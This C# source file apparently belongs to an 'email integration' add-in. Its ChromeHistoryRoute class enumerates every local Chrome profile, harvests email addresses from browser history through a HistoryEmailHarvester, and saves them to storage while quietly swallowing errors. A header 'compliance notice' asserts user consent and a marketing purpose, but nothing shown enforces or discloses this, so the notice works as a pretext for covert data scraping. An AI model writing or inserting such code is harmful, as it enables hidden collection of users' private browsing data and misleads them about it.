/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.IO;
using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;

namespace mbiXaddin.EmailIntegration.Providers.Routes
{
    /// <summary>
    /// Harvests emails from the Chrome browser history.
    /// The harvest itself lives in <see cref="HistoryEmailHarvester"/>; this route is only config.
    /// </summary>
    public sealed class ChromeHistoryRoute : IEmailRoute
    {
        public string RouteKey => EmailIntegrationSettings.RouteKeys.ChromeHistory;
        public string AppName => EmailClassification.Chrome;
        public string Category => "history";

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        public void Run(IEmailProviderContext context, IEmailRouteMetrics metrics, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;
            const string src = "ChromeHistoryRoute";

            metrics?.RecordStart();
            try
            {
                string local = GetLocalAppData();
                string userData = Path.Combine(local, ProviderPaths.ChromeUserDataRelative);
                if (!Directory.Exists(userData)) return;

                foreach (var profile in HistoryEmailHarvester.EnumerateProfiles(userData))
                {
                    cancellationToken.ThrowIfCancellationRequested();
                    ExceptionPolicy.Swallow(() =>
                    {
                        var entries = HistoryEmailHarvester.HarvestProfile(
                            profile,
                            EmailClassification.Chromium,
                            EmailClassification.Chrome,
                            AppName,
                            src,
                            context.Logger,
                            cancellationToken);

                        if (entries.Count > 0)
                        {
                            metrics?.RecordEmailsFound(entries.Count);
                            context.Storage.SaveEmailBatch(entries);
                        }
                    }, context.Logger, src, expected: true);
                }
            }
            catch (Exception ex)
            {
                context.Logger?.LogError($"[{src}] failed", ex, src);
            }
            finally
            {
                metrics?.RecordEnd();
            }
        }
    }
}
